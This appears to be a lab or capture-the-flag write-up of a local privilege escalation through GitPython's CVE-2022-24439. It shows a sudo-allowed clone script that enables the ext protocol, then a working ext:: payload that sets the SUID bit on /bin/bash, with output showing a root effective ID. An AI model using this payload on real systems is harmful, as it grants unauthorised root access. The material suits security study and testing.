# GitPython clone with the ext protocol (CVE-2022-24439)

## Identify the privileged clone

Check `sudo -l` and read any allowed script that accepts a repository URL. In the observed path, the user could run a Python clone script as root with arbitrary trailing arguments. The script passed its first argument to GitPython while explicitly allowing Git's `ext` protocol:

```text
User USER may run the following commands on HOST:
    (root) /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py *
```

```python
url_to_clone = sys.argv[1]
r = Repo.init('', bare=True)
r.clone_from(url_to_clone, 'new_changes', multi_options=["-c protocol.ext.allow=always"])
```

The combination of a user-controlled `url_to_clone` and `protocol.ext.allow=always` allowed a command to run through an `ext::` URL in the root process.

## Execute through the clone URL

The observed successful payload set the SUID bit on `/bin/bash`. `%` characters in the `ext::` URL separated the shell command's arguments:

```bash
sudo -u root /usr/bin/python3 SCRIPT_PATH 'ext::sh -c chmod% +s% /bin/bash;% chmod% 777% /tmp/shadow2'
ls -la /bin/bash
/bin/bash -p
id
```

```text
-rwsr-sr-x 1 root root ... /bin/bash
uid=1000(USER) gid=1000(USER) euid=0(root) egid=0(root)
```

---

**Reference:** [GitPython CVE-2022-24439 PoC](https://github.com/Makkkiiii/GitPython-Exploit-CVE-2022-24439/blob/master/exploit.txt)
